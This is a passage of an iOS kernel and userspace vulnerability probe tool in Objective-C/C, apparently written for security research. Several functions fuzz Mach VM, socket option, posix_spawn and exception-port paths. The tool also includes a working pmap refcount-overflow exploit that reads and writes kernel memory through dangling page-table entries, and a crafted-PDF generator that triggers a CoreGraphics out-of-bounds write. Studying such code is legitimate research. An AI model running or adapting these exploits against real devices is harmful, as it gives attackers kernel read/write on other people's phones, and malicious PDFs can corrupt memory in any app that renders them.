    NSMutableData *proto = [NSMutableData dataWithData:mr_pb_field(1, payload)];
    NSData *idData = [[NSString stringWithUTF8String:ident]
                      dataUsingEncoding:NSUTF8StringEncoding];
    [proto appendData:mr_pb_field(2, idData)];

    __block BOOL gotResp = NO;
    fn(136, @{ @"kMRMediaRemoteOptionPlaybackSessionData": proto },
       dispatch_get_main_queue(), ^(NSDictionary *r) {
           gotResp = YES;
           printf("[i] mrd: response %@\n", r);
       });

    // poll for the file for ~3s (daemon cleans up ~2ms after write on macOS;
    // on iOS check both marker and traversal result)
    for (int i = 0; i < 30; i++) {
        if (access(target, F_OK) == 0) {
            printf("[i] mrd: FILE APPEARED at %s - traversal write works!\n",
                   target);
            sum_line("mrd: traversal write CONFIRMED -> %s", target);
            unlink(target);
            return;
        }
        usleep(100000);
    }
    printf("[i] mrd: no file after 3s resp=%d - write blocked or cleaned\n",
           gotResp);
    sum_line("mrd: no marker file (resp=%d) - likely patched/blocked", gotResp);
}

// ===== Mach VM / memory-entry edge cases =====
// Port of hidgate-poc candprobe runMachTests + runVMProtectProbe.
// 18.7.10 diff added a NEW validation block inside
// mach_make_memory_entry_internal (size/flag vs entry offset check) ->
// prime suspect for CVE-2026-43724-class bugs. Sizes/deltas/unaligned
// prot combos stress exactly that path.
static void machvm_edge_probe(void)
{
    printf("[machvm] memory-entry + vm_protect edge cases\n");
    sum_line("machvm: edge-case probe start");
    mach_port_t task = mach_task_self();

    vm_address_t base = 0;
    if (vm_allocate(task, &base, 0x4000, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
        printf("[machvm] vm_allocate failed\n");
        return;
    }
    memset((void *)base, 0x42, 0x4000);

    static const uint64_t sizes[] = {
        0x1000, 0x4000, 0x8000, 0x100000000ULL,
        0x7fffffffffffffffULL, 0x8000000000000000ULL,
        0xffffffffffffffffULL, 0x0,
    };
    for (unsigned i = 0; i < sizeof(sizes)/sizeof(sizes[0]); i++) {
        uint64_t sz = sizes[i];
        mach_port_t obj = MACH_PORT_NULL;
        kern_return_t kr = mach_make_memory_entry_64(task, &sz, base,
            VM_PROT_READ | VM_PROT_WRITE, &obj, MACH_PORT_NULL);
        printf("[machvm] mme size=0x%llx -> kr=0x%x obj=%u outsz=0x%llx\n",
               (unsigned long long)sizes[i], kr, obj, (unsigned long long)sz);
        if (obj != MACH_PORT_NULL) mach_port_deallocate(task, obj);
    }

    static const uint64_t deltas[] = {
        0, 1, 0x1000, 0x4000, 0x8000, 0xfffffffffffff000ULL,
    };
    for (unsigned i = 0; i < sizeof(deltas)/sizeof(deltas[0]); i++) {
        uint64_t a = base + deltas[i];
        uint64_t sz = 0x4000;
        mach_port_t obj = MACH_PORT_NULL;
        kern_return_t kr = mach_make_memory_entry_64(task, &sz, a,
            VM_PROT_READ | VM_PROT_WRITE, &obj, MACH_PORT_NULL);
        printf("[machvm] mme delta=0x%llx -> kr=0x%x obj=%u\n",
               (unsigned long long)deltas[i], kr, obj);
        if (obj != MACH_PORT_NULL) mach_port_deallocate(task, obj);
    }

    // vm_protect: prot x size matrix + set_max + unaligned
    static const int prots[] = {
        0, VM_PROT_READ, VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE,
        VM_PROT_COPY, VM_PROT_READ | VM_PROT_COPY, VM_PROT_WRITE | VM_PROT_COPY,
    };
    static const uint64_t psz[] = { 0, 1, 0x1000, 0x4000, 0x8000, 0x10000 };
    for (unsigned p = 0; p < sizeof(prots)/sizeof(prots[0]); p++) {
        for (unsigned s = 0; s < sizeof(psz)/sizeof(psz[0]); s++) {
            vm_address_t a = 0;
            if (vm_allocate(task, &a, 0x10000, VM_FLAGS_ANYWHERE) != KERN_SUCCESS)
                break;
            kern_return_t kr = vm_protect(task, a, (vm_size_t)psz[s], 0, prots[p]);
            if (kr != KERN_SUCCESS || psz[s] == 0)
                printf("[machvm] vm_protect prot=0x%x sz=0x%llx -> kr=0x%x\n",
                       prots[p], (unsigned long long)psz[s], kr);
            vm_deallocate(task, a, 0x10000);
        }
    }
    for (int sm = 0; sm <= 1; sm++) {
        kern_return_t kr = vm_protect(task, base + 1, 0x2000, sm,
                                      VM_PROT_READ | VM_PROT_WRITE);
        printf("[machvm] vm_protect unaligned set_max=%d -> kr=0x%x\n", sm, kr);
    }
    vm_protect(task, base, 0x4000, 0, VM_PROT_READ | VM_PROT_WRITE | VM_PROT_COPY);
    vm_deallocate(task, base, 0x4000);
    printf("[machvm] done\n");
    sum_line("machvm: edge cases done (no panic)");
}

// ===== SO_RESOLVER_SIGNATURE length sweep =====
// Port of candprobe runResolverSignatureProbe. 18.7.9 changed _sosetoptlock;
// this option reaches NECP via setsockopt. Length sweep 0..1MB.
#ifndef SO_RESOLVER_SIGNATURE
#define SO_RESOLVER_SIGNATURE 0x1131
#endif
static void resolver_sig_probe(void)
{
    printf("[rslvr] SO_RESOLVER_SIGNATURE sweep start\n");
    sum_line("rslvr: resolver-signature sweep start");
    int fams[] = { AF_INET, AF_INET6 };
    int types[] = { SOCK_STREAM, SOCK_DGRAM };
    static const size_t lens[] = {
        0,1,2,4,8,16,32,64,128,256,512,1024,2048,4096,8192,16384,32768,
        65536,131072,262144,524288,1048576,
    };
    int anomalies = 0;
    for (unsigned f = 0; f < 2; f++) {
        for (unsigned t = 0; t < 2; t++) {
            int fd = socket(fams[f], types[t], 0);
            if (fd < 0) continue;
            for (unsigned i = 0; i < sizeof(lens)/sizeof(lens[0]); i++) {
                size_t len = lens[i];
                uint8_t *buf = calloc(1, len ? len : 1);
                if (!buf) break;
                memset(buf, 0x41, len);
                if (len >= 4) { uint32_t h = (uint32_t)len; memcpy(buf, &h, 4); }
                errno = 0;
                int r = setsockopt(fd, SOL_SOCKET, SO_RESOLVER_SIGNATURE,
                                   buf, (socklen_t)len);
                int e = errno;
                if (r == 0 || e != EINVAL)
                    printf("[rslvr] fam=%d type=%d len=%zu -> r=%d errno=%d%s\n",
                           fams[f], types[t], len, r, e,
                           (r == 0 || e != EINVAL) ? " <<<" : "");
                if (r == 0) anomalies++;
                free(buf);
            }
            close(fd);
        }
    }
    printf("[rslvr] done accepted=%d\n", anomalies);
    sum_line("rslvr: done accepted=%d", anomalies);
}

// ===== posix_spawn attr/file_actions matrix =====
// Port of candprobe runPosixSpawnProbe. 18.7.10 diff touched posix_spawn
// (new flag check at +0x2844). Exercises attr/factions NULL combos.
static void posix_spawn_probe(void)
{
    printf("[spawn] posix_spawn attr matrix start\n");
    sum_line("spawn: posix_spawn matrix start");
    const char *path = [[[NSBundle mainBundle] executablePath] UTF8String];
    char *argv[] = { (char *)path, "--avetest-child", NULL };
    char *envp[] = { NULL };

    posix_spawnattr_t attr;
    int ar = posix_spawnattr_init(&attr);
    if (ar == 0) {
        posix_spawnattr_setflags(&attr,
            POSIX_SPAWN_SETSIGDEF | POSIX_SPAWN_SETSIGMASK |
            POSIX_SPAWN_SETPGROUP | POSIX_SPAWN_RESETIDS);
    }
    posix_spawn_file_actions_t fa;
    int far = posix_spawn_file_actions_init(&fa);
    if (far == 0) {
        posix_spawn_file_actions_addclose(&fa, 0);
        posix_spawn_file_actions_adddup2(&fa, 1, 2);
        posix_spawn_file_actions_addopen(&fa, 3, "/dev/null", O_RDONLY, 0);
    }

    struct { const char *name; posix_spawn_file_actions_t *fa; posix_spawnattr_t *attr; } cases[] = {
        { "null/null", NULL, NULL },
        { "fa/null",  far == 0 ? &fa : NULL, NULL },
        { "null/attr", NULL, ar == 0 ? &attr : NULL },
        { "fa/attr",  far == 0 ? &fa : NULL, ar == 0 ? &attr : NULL },
    };
    for (unsigned i = 0; i < 4; i++) {
        pid_t pid = 0; errno = 0;
        int r = posix_spawn(&pid, path, cases[i].fa, cases[i].attr, argv, envp);
        int e = errno;
        printf("[spawn] %s -> r=%d errno=%d pid=%d\n", cases[i].name, r, e, pid);
        if (r == 0 && pid > 0) {
            usleep(50000);
            kill(pid, SIGKILL);
            int st; waitpid(pid, &st, 0);
        }
        usleep(50000);
    }
    if (far == 0) posix_spawn_file_actions_destroy(&fa);
    if (ar == 0) posix_spawnattr_destroy(&attr);
    printf("[spawn] done\n");
    sum_line("spawn: matrix done - kernel alive");
}

// ===== IPv6 multicast / setmoptions fuzz =====
// 18.7.10 diff touched _ip6_setmoptions + _inp_join_group + _ip6_do_fragmentation.
// All reachable via setsockopt on a plain IPv6 socket - no root needed.
static void ip6mcast_probe(void)
{
    printf("[ip6mc] ipv6 multicast/options fuzz start\n");
    sum_line("ip6mc: ip6 setmoptions/join-group fuzz start");

    int anomalies = 0;
    int fd = socket(AF_INET6, SOCK_DGRAM, 0);
    if (fd < 0) { printf("[ip6mc] socket6 failed\n"); return; }

    // join/leave group with mutated group_addrs and ifindices
    // raw ABI-compatible structs (iOS SDK lacks some BSD types)
    static const uint8_t groups[6][16] = {
        {0xff,0x02,0,0,0,0,0,0,0,0,0,0,0,0,0,0x01}, // ff02::1 all-nodes
        {0xff,0x02,0,0,0,0,0,0,0,0,0,0,0,0,0,0x02}, // ff02::2 routers
        {0xff,0x05,0,0,0,0,0,0,0,0,0,0,0,0,0,0x01},
        {0xff,0x0e,0,0,0,0,0,0,0,0,0,0,0,0,0,0x01}, // site-scope
        {0xff,0x0f,0,0,0,0,0,0,0,0,0,0,0,0,0,0x01}, // global
        {0xff,0x02,0,0,0,0,0,0,0,0,0,0,0,0,0,0xfb}, // mDNS
    };
    uint32_t ifs[] = { 0, 1, 2, 0x7fffffff, 0xffffffff, 0x80000000 };
    // kernel ipv6_mreq = { struct in6_addr(16B); unsigned int interface }
    struct { uint8_t maddr[16]; uint32_t ifindex; } mreq;
    for (unsigned g = 0; g < 6; g++) {
        for (unsigned i = 0; i < sizeof(ifs)/sizeof(ifs[0]); i++) {
            memset(&mreq, 0, sizeof(mreq));
            memcpy(mreq.maddr, groups[g], 16);
            mreq.ifindex = ifs[i];
            errno = 0;
            int r = setsockopt(fd, IPPROTO_IPV6, IPV6_JOIN_GROUP,
                               &mreq, sizeof(mreq));
            if (r == 0 || errno != EADDRNOTAVAIL)
                printf("[ip6mc] join g=%u if=%u -> r=%d errno=%d%s\n",
                       g, ifs[i], r, errno, r == 0 ? " <<<accepted" : "");
            if (r == 0) anomalies++;
            r = setsockopt(fd, IPPROTO_IPV6, IPV6_LEAVE_GROUP,
                           &mreq, sizeof(mreq));
        }
    }
    printf("[ip6mc] join/leave done anomalies=%d\n", anomalies);

    // source-filter joins (MCAST_JOIN_SOURCE_GROUP) on same socket family
    // raw group_source_req = { u32 ifindex; sockaddr_storage group; source }
    uint8_t gsr[4 + 128 + 128];
    memset(gsr, 0, sizeof(gsr));
    *(uint32_t *)gsr = 0;                       // gsr_interface
    uint8_t *gg = gsr + 4;                      // gsr_group (sockaddr_storage)
    gg[0] = sizeof(struct sockaddr_in6); gg[1] = AF_INET6;
    memcpy(gg + 8, groups[0], 16);              // sin6_addr @ +8
    uint8_t *gs = gsr + 4 + 128;                // gsr_source
    gs[0] = sizeof(struct sockaddr_in6); gs[1] = AF_INET6;
    gs[8 + 15] = 1;                             // source ::1 low byte
    for (unsigned i = 0; i < 2; i++) {
        int opts[] = { MCAST_JOIN_SOURCE_GROUP, MCAST_LEAVE_SOURCE_GROUP };
        errno = 0;
        int r = setsockopt(fd, IPPROTO_IPV6, opts[i], gsr, sizeof(gsr));
        if (r == 0 || errno != EINVAL)
            printf("[ip6mc] srcfilter opt=%d -> r=%d errno=%d%s\n",
                   opts[i], r, errno, r == 0 ? " <<<accepted" : "");
    }
    close(fd);

    // hoplimit / pktinfo / multicast-if sweeps
    fd = socket(AF_INET6, SOCK_DGRAM, 0);
    int32_t vals[] = { -1, 0, 1, 255, 256, 0x7fffffff, (int32_t)0x80000000 };
    for (unsigned i = 0; i < sizeof(vals)/sizeof(vals[0]); i++) {
        errno = 0;
        int r = setsockopt(fd, IPPROTO_IPV6, IPV6_MULTICAST_HOPS,
                           &vals[i], sizeof(vals[i]));
        if (r == 0 || errno != EINVAL)
            printf("[ip6mc] hops=%d -> r=%d errno=%d\n", vals[i], r, errno);
        errno = 0;
        r = setsockopt(fd, IPPROTO_IPV6, IPV6_MULTICAST_IF,
                       &vals[i], sizeof(vals[i]));
        if (r == 0 || errno != EINVAL)
            printf("[ip6mc] mcast_if=%d -> r=%d errno=%d%s\n",
                   vals[i], r, errno, r == 0 ? " <<<" : "");
    }
    close(fd);
    printf("[ip6mc] done\n");
    sum_line("ip6mc: done - kernel alive");
}

// ===== exception ports edge cases =====
// 18.7.10 diff touched _exception_deliver + _set_exception_ports_validation.
// task_set_exception_ports with mask/flavor/port combos + a real fault.
static void excport_probe(void)
{
    printf("[excpt] exception-ports edge probe start\n");
    sum_line("excpt: exception_deliver probe start");
    mach_port_t task = mach_task_self();

    mach_port_t ports[4] = { MACH_PORT_NULL, MACH_PORT_NULL,
                             MACH_PORT_NULL, MACH_PORT_NULL };
    mach_msg_type_number_t pc = 4;
    kern_return_t kr = mach_port_allocate(task, MACH_PORT_RIGHT_RECEIVE, &ports[0]);
    if (kr == KERN_SUCCESS) {
        mach_port_insert_right(task, ports[0], ports[0], MACH_MSG_TYPE_MAKE_SEND);
        ports[1] = ports[0]; // dead-name style dup
        ports[2] = 0xdeadc0de; // bogus name
        ports[3] = ports[0];
    }
    // valid exception port set: EXC_MASK_ALL, flavors 1..3
    for (int fl = 1; fl <= 3; fl++) {
        kr = task_set_exception_ports(task, EXC_MASK_ALL, ports[0], fl,
                                      MACH_EXCEPTION_CODES);
        printf("[excpt] set_exc fl=%d -> kr=0x%x\n", fl, kr);
    }
    // invalid flavor / huge mask / NULL port
    kr = task_set_exception_ports(task, EXC_MASK_ALL, MACH_PORT_NULL, 0,
                                  MACH_EXCEPTION_CODES);
    printf("[excpt] set_exc nullport -> kr=0x%x\n", kr);
    kr = task_set_exception_ports(task, 0xffffffff, ports[0], 99,
                                  MACH_EXCEPTION_CODES);
    printf("[excpt] set_exc mask=ff fl=99 -> kr=0x%x\n", kr);
    kr = task_set_exception_ports(task, 0, ports[0], 1, 0);
    printf("[excpt] set_exc mask=0 -> kr=0x%x\n", kr);

    // restore default (do NOT trigger a fault here - would kill the sweep)
    task_set_exception_ports(task, EXC_MASK_ALL, MACH_PORT_NULL, 0,
                             MACH_EXCEPTION_CODES);
    printf("[excpt] done\n");
    sum_line("excpt: done - kernel alive");
}

// ===== IPv6 fragmentation / loopback reassembly =====
// 18.7.10 diff touched _ip6_do_fragmentation. Loopback UDPv6 datagrams
// larger than 1280 force kernel frag+reassembly on ::1.
static void ip6frag_probe(void)
{
    printf("[ip6fr] ipv6 fragmentation probe start\n");
    sum_line("ip6fr: frag/reassembly probe start");
    int rx = socket(AF_INET6, SOCK_DGRAM, 0);
    int tx = socket(AF_INET6, SOCK_DGRAM, 0);
    if (rx < 0 || tx < 0) { printf("[ip6fr] socket fail\n"); return; }
    struct sockaddr_in6 a;
    memset(&a, 0, sizeof(a));
    a.sin6_family = AF_INET6;
    a.sin6_port = htons(45678);
    a.sin6_addr = in6addr_loopback;
    if (bind(rx, (struct sockaddr *)&a, sizeof(a)) != 0) {
        printf("[ip6fr] bind errno=%d\n", errno);
        close(rx); close(tx); return;
    }
    // non-blocking-ish: send then drain
    uint8_t *buf = malloc(70000);
    memset(buf, 0x5a, 70000);
    struct timeval tv = { .tv_sec = 0, .tv_usec = 200000 };
    setsockopt(rx, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    static const size_t sizes[] = {
        1280, 1281, 1440, 2000, 4000, 8192, 16384, 32768, 65507, 65508,
    };
    for (unsigned i = 0; i < sizeof(sizes)/sizeof(sizes[0]); i++) {
        ssize_t s = sendto(tx, buf, sizes[i], 0,
                           (struct sockaddr *)&a, sizeof(a));
        printf("[ip6fr] send %zu -> %zd errno=%d\n", sizes[i], s, errno);
        // drain whatever arrived
        int got = 0;
        for (;;) {
            ssize_t r = recv(rx, buf, 70000, MSG_DONTWAIT);
            if (r <= 0) break;
            got++;
        }
        if (s > 0 && got == 0)
            printf("[ip6fr]   size %zu: no reassembly (dropped?)\n", sizes[i]);
    }
    // IPV6_USE_MIN_MTU / frag-size knobs
#ifndef IPV6_USE_MIN_MTU
#define IPV6_USE_MIN_MTU 0x24
#endif
#ifndef IPV6_HOPOPTS
#define IPV6_HOPOPTS 54
#endif
#ifndef IPV6_DSTOPTS
#define IPV6_DSTOPTS 60
#endif
    int32_t mn = 1280;
    setsockopt(tx, IPPROTO_IPV6, IPV6_USE_MIN_MTU, &mn, sizeof(mn));
    for (unsigned i = 0; i < 3; i++) {
        ssize_t s = sendto(tx, buf, 4000, 0,
                           (struct sockaddr *)&a, sizeof(a));
        printf("[ip6fr] minmtu send -> %zd errno=%d\n", s, errno);
    }
    free(buf);
    close(rx); close(tx);

    // CVE-2026-28897 reachability: ip6_output frag underflow needs
    // hlen+8 > mtu via extension headers. HOPOPTS/DSTOPTS are suser-gated,
    // but the sendmsg-cmsg and RTHDR-type2 paths may differ.
    tx = socket(AF_INET6, SOCK_DGRAM, 0);
    if (tx >= 0) {
        // try setsockopt HOPOPTS/DSTOPTS (expect EPERM if gated)
        uint8_t extbuf[2048]; memset(extbuf, 0, sizeof(extbuf));
        extbuf[0] = 6; // hdr ext len = 6*8+8 = 56 bytes min unit
        for (unsigned i = 1; i < sizeof(extbuf); i++) extbuf[i] = 1; // PadN
        errno = 0;
        int r = setsockopt(tx, IPPROTO_IPV6, IPV6_HOPOPTS,
                           extbuf, sizeof(extbuf));
        printf("[ip6fr] HOPOPTS setsockopt 2048 -> r=%d errno=%d%s\n",
               r, errno, r == 0 ? " <<<UNPRIV-OK" : "");
        errno = 0;
        r = setsockopt(tx, IPPROTO_IPV6, IPV6_DSTOPTS,
                       extbuf, sizeof(extbuf));
        printf("[ip6fr] DSTOPTS setsockopt 2048 -> r=%d errno=%d%s\n",
               r, errno, r == 0 ? " <<<UNPRIV-OK" : "");

        // sendmsg cmsg path: IPV6_HOPOPTS as ancillary data
        char cbuf[CMSG_SPACE(sizeof(extbuf))];
        memset(cbuf, 0, sizeof(cbuf));
        struct msghdr mh; memset(&mh, 0, sizeof(mh));
        mh.msg_name = &a; mh.msg_namelen = sizeof(a);
        mh.msg_iov = NULL; mh.msg_iovlen = 0;
        mh.msg_control = cbuf; mh.msg_controllen = sizeof(cbuf);
        struct cmsghdr *cm = CMSG_FIRSTHDR(&mh);
        if (cm) {
            cm->cmsg_level = IPPROTO_IPV6;
            cm->cmsg_type = IPV6_HOPOPTS;
            cm->cmsg_len = CMSG_LEN(sizeof(extbuf));
            memcpy(CMSG_DATA(cm), extbuf, sizeof(extbuf));
        }
        uint8_t payload[2000]; memset(payload, 0x33, sizeof(payload));
        struct iovec iov; iov.iov_base = payload; iov.iov_len = sizeof(payload);
        mh.msg_iov = &iov; mh.msg_iovlen = 1;
        errno = 0;
        ssize_t s = sendmsg(tx, &mh, 0);
        printf("[ip6fr] sendmsg HOPOPTS cmsg -> %zd errno=%d%s\n",
               s, errno, s > 0 ? " <<<SENT" : "");
        close(tx);
    }
    printf("[ip6fr] done\n");
    sum_line("ip6fr: done - kernel alive");
}

// ===== PF_KEY reachability + minimal message =====
// 18.7.10 diff touched _key_spdadd/_key_validate_address_ext_pair/
// _key_spddisable. socket() itself tells us if it's root-gated on iOS.
#ifndef PF_KEY
#define PF_KEY 15
#endif
#ifndef PF_KEY_V2
#define PF_KEY_V2 2
#endif
static void pfkey_probe(void)
{
    printf("[pfkey] PF_KEY probe start\n");
    sum_line("pfkey: PF_KEY reachability start");
    int fd = socket(PF_KEY, SOCK_RAW, PF_KEY_V2);
    if (fd < 0) {
        printf("[pfkey] socket(PF_KEY) errno=%d - root-gated\n", errno);
        sum_line("pfkey: socket denied errno=%d", errno);
        return;
    }
    printf("[pfkey] socket ok fd=%d - reachable!\n", fd);
    // minimal SADB_GETSPI-ish / SADB_DUMP probe: just send empty msg
    uint8_t msg[128]; memset(msg, 0, sizeof(msg));
    // sockaddr_pf not in iOS SDK; generic sockaddr with PF_KEY family is
    // layout-compatible for the pf_msg path (sa_len/sa_family first).
    struct sockaddr pfa;
    memset(&pfa, 0, sizeof(pfa));
    pfa.sa_len = sizeof(pfa);
    pfa.sa_family = PF_KEY;
    errno = 0;
    ssize_t s = sendto(fd, msg, sizeof(msg), 0,
                       (struct sockaddr *)&pfa, sizeof(pfa));
    printf("[pfkey] sendto -> %zd errno=%d\n", s, errno);
    // try recv briefly
    uint8_t rb[512];
    struct timeval tv = { .tv_sec = 0, .tv_usec = 300000 };
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    ssize_t r = recv(fd, rb, sizeof(rb), 0);
    printf("[pfkey] recv -> %zd errno=%d\n", r, errno);
    close(fd);
    printf("[pfkey] done\n");
    sum_line("pfkey: done - kernel alive");
}

// ===== pmap pt_desc refcount overflow -> dangling L3 PTE (physical UAF) =====
// Port of Indegosblade/pmap-tte-remove poc_v13_rw_proof.c (Kevin Estrada).
// uint16 pt_desc refcount wraps at 65537 MAP_SHARED maps of one page; one
// unmap frees the L3 table while 64 PTEs dangle -> kernel R/W into freed phys.
// Confirmed A13/A17/A19; A12 untested - this probe self-diagnoses.
// Pure Mach traps, no entitlements. Unmapping dangling PTEs at the end may
// panic (pmap_tte_remove inconsistent-state assertion) = bug confirmed.
extern kern_return_t mach_vm_allocate(vm_map_t, uint64_t *, uint64_t, int);
extern kern_return_t mach_vm_deallocate(vm_map_t, uint64_t, uint64_t);
extern kern_return_t mach_vm_map(vm_map_t, uint64_t *, uint64_t,
    uint64_t, int, mach_port_t, uint64_t,
    boolean_t, vm_prot_t, vm_prot_t, vm_inherit_t);
extern kern_return_t mach_make_memory_entry_64(vm_map_t, uint64_t *,
    uint64_t, vm_prot_t, mach_port_t *, mach_port_t);

#define PMAP_OVERFLOW  65537
#define PMAP_KEEP      64
#define PMAP_PAGE      16384
#define PMAP_SENTINEL  0x41

static void pmap_refcount_probe(void)
{
    printf("[pmap] pt_desc uint16 refcount overflow probe (pmap-tte-remove)\n");
    sum_line("pmap: refcount-overflow PUAF probe start");

    uint64_t backing = 0;
    if (mach_vm_allocate(mach_task_self(), &backing, PMAP_PAGE,
                         VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
        printf("[pmap] mach_vm_allocate failed\n");
        return;
    }
    memset((void *)backing, PMAP_SENTINEL, PMAP_PAGE);

    uint64_t esz = PMAP_PAGE;
    mach_port_t entry = MACH_PORT_NULL;
    kern_return_t kr = mach_make_memory_entry_64(mach_task_self(), &esz,
        (uint64_t)backing, VM_PROT_READ | VM_PROT_WRITE, &entry,
        MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        printf("[pmap] make_memory_entry kr=%d\n", kr);
        mach_vm_deallocate(mach_task_self(), backing, PMAP_PAGE);
        return;
    }
    printf("[pmap] backing=0x%llx entry=0x%x\n",
           (unsigned long long)backing, entry);

    uint64_t *maps = calloc(PMAP_OVERFLOW, sizeof(*maps));
    if (!maps) { printf("[pmap] calloc failed\n"); return; }

    int created = 0;
    uint64_t t0 = mach_absolute_time();
    for (int i = 0; i < PMAP_OVERFLOW; i++) {
        uint64_t a = 0;
        kr = mach_vm_map(mach_task_self(), &a, PMAP_PAGE, 0,
                         VM_FLAGS_ANYWHERE, entry, 0, FALSE,
                         VM_PROT_READ | VM_PROT_WRITE,
                         VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_NONE);
        if (kr != KERN_SUCCESS) {
            printf("[pmap] map failed i=%d kr=%d created=%d\n", i, kr, created);
            break;
        }
        maps[created++] = a;
        if (created % 8192 == 0) {
            printf("[pmap] mapped %d/%d\n", created, PMAP_OVERFLOW);
            sum_line("pmap: mapped %d", created);
        }
    }
    printf("[pmap] OVERFLOW phase done created=%d (refcount=%d mod 65536)\n",
           created, created % 65536);
    if (created < PMAP_OVERFLOW) {
        // partial overflow still wraps if >= 65537; below that no wrap
        sum_line("pmap: only %d maps - refcount wrap needs %d", created, PMAP_OVERFLOW);
    }

    int to_free = created - PMAP_KEEP;
    if (to_free > 0) {
        for (int i = created - 1; i >= PMAP_KEEP; i--)
            mach_vm_deallocate(mach_task_self(), maps[i], PMAP_PAGE);
        printf("[pmap] freed %d, keeping %d dangling PTEs\n", to_free, PMAP_KEEP);
        sum_line("pmap: L3 table freed, %d dangling PTEs", PMAP_KEEP);
    }

    // kernel read+write proof through dangling PTEs
    int kreads = 0, confirmed = 0;
    for (int i = 0; i < PMAP_KEEP && i < created; i++) {
        volatile uint64_t *p64 = (volatile uint64_t *)maps[i];
        volatile unsigned char *p8 = (volatile unsigned char *)maps[i];
        uint64_t v = *p64;
        int looks_pte = ((v & 3) == 3) && ((v >> 12) != 0);
        int not_sentinel = (v != 0x4141414141414141ULL) && (v != 0);
        if (looks_pte || not_sentinel) kreads++;
        *p8 = 0xBB;
        if (*p8 == 0xBB) confirmed++;
        if (i < 8 || looks_pte)
            printf("[pmap] [%d] pte=0x%016llx %s w=%s\n", i,
                   (unsigned long long)v,
                   looks_pte ? "KERNEL-PTE" : (not_sentinel ? "KDATA" : "zero"),
                   (*p8 == 0xBB) ? "ok" : "stale");
    }
    printf("[pmap] RESULT kreads=%d/%d writes=%d/%d\n",
           kreads, PMAP_KEEP, confirmed, PMAP_KEEP);
    if (kreads > 0 && confirmed > 0)
        sum_line("pmap: KERNEL R/W via dangling PTE CONFIRMED kreads=%d writes=%d",
                 kreads, confirmed);
    else if (confirmed > 0)
        sum_line("pmap: write-through %d/%d (reads raced zeroing)", confirmed, PMAP_KEEP);
    else
        sum_line("pmap: no write-through - A12 refcount likely differs/patched");

    // unmap dangling PTEs: on vulnerable kernels this fires pmap_tte_remove
    // inconsistent-state panic = bug confirmed even without RW proof
    printf("[pmap] unmapping dangling PTEs (panic = bug confirmed)\n");
    for (int i = 0; i < PMAP_KEEP && i < created; i++)
        mach_vm_deallocate(mach_task_self(), maps[i], PMAP_PAGE);
    mach_port_deallocate(mach_task_self(), entry);
    mach_vm_deallocate(mach_task_self(), backing, PMAP_PAGE);
    free(maps);
    printf("[pmap] done (no panic - kernel handled it)\n");
    (void)t0;
}

// ===== CVE-2026-112611: CoreGraphics PDF ShadingType5 OOB write =====
// SKVLENT iOS27 PoC port: Type5 shading + multi-output Type2 function
// writes more components than the per-vertex record holds (userspace OOB
// write in _cg_shading_type5_draw, fixed only in 27.2 -> live on 18.7.8).
// Sweep output counts; renderer fault = bug confirmed.
static NSData *cgshading_build_pdf(int outputs)
{
    static const uint8_t pat[5] = {0x40,0x40,0x80,0x80,0xC0};
    NSMutableData *stream = [NSMutableData dataWithLength:208896];
    uint8_t *sp = stream.mutableBytes;
    for (int i = 0; i < 208896; i++) sp[i] = pat[i % 5];

    NSMutableString *list = [NSMutableString string];
    for (int c = 0; c < outputs; c++) {
        if (c) [list appendString:@" "];
        [list appendString:@"0.5"];
    }
    NSString *objs[7];
    objs[1] = @"<< /Type /Catalog /Pages 2 0 R >>";
    objs[2] = @"<< /Type /Pages /Kids [3 0 R] /Count 1 >>";
    objs[3] = @"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] "
              "/Resources << /Shading << /Sh1 5 0 R >> >> /Contents 4 0 R >>";
    // obj4 has stream
    objs[5] = [NSString stringWithFormat:
        @"<< /ShadingType 5 /ColorSpace /DeviceCMYK /BitsPerCoordinate 8 "
        @"/BitsPerComponent 8 /VerticesPerRow 136 /Decode [0 200 0 200 0 1] "
        @"/Function 6 0 R /Length %lu >>",
        (unsigned long)stream.length];
    objs[6] = [NSString stringWithFormat:
        @"<< /FunctionType 2 /Domain [0 1] /N 1 /C0 [%@] /C1 [%@] >>",
        list, list];

    NSMutableData *out = [NSMutableData data];
    const char *hdr = "%PDF-1.7\n";
    [out appendBytes:hdr length:strlen(hdr)];
    uint8_t magic[6] = {0x25,0xE2,0xE3,0xCF,0xD3,0x0A};
    [out appendBytes:magic length:6];
    uint32_t offsets[7] = {0};
    for (int k = 1; k <= 6; k++) {
        offsets[k] = (uint32_t)out.length;
        NSString *head = k == 4
            ? [NSString stringWithFormat:@"%d 0 obj\n<< /Length 8 >>\nstream\n /Sh1 sh\nendstream", k]
            : [NSString stringWithFormat:@"%d 0 obj\n%@", k, objs[k]];
        if (k == 5) {
            head = [NSString stringWithFormat:@"%d 0 obj\n%@\nstream\n", k, objs[k]];
        }
        [out appendData:[head dataUsingEncoding:NSUTF8StringEncoding]];
        if (k == 5) {
            [out appendData:stream];
            const char *es = "\nendstream";
            [out appendBytes:es length:strlen(es)];
        }
        const char *eo = "\nendobj\n";
        [out appendBytes:eo length:strlen(eo)];
    }
    NSMutableString *table = [NSMutableString stringWithString:
        @"xref\n0 7\n0000000000 65535 f \n"];
    for (int i = 1; i <= 6; i++)
        [table appendFormat:@"%010u 00000 n \n", offsets[i]];
    uint32_t startxref = (uint32_t)out.length;
    [table appendFormat:@"trailer\n<< /Size 7 /Root 1 0 R >>\nstartxref\n%u\n%%%%EOF\n", startxref];
    [out appendData:[table dataUsingEncoding:NSUTF8StringEncoding]];
    return out;
}

static void cgshading_probe(void)
{
    printf("[cgsh] CVE-2026-112611 shading OOB probe start\n");
    sum_line("cgsh: shading OOB probe start");
    static const int counts[] = { 5, 8, 16, 32, 64, 96, 127, 136 };
    for (unsigned ci = 0; ci < sizeof(counts)/sizeof(counts[0]); ci++) {
        int outputs = counts[ci];
        NSData *pdf = cgshading_build_pdf(outputs);
        CGDataProviderRef prov = CGDataProviderCreateWithCFData(
            (__bridge CFDataRef)pdf);
        if (!prov) { printf("[cgsh] provider fail\n"); continue; }
        CGPDFDocumentRef doc = CGPDFDocumentCreateWithProvider(prov);
        CGDataProviderRelease(prov);
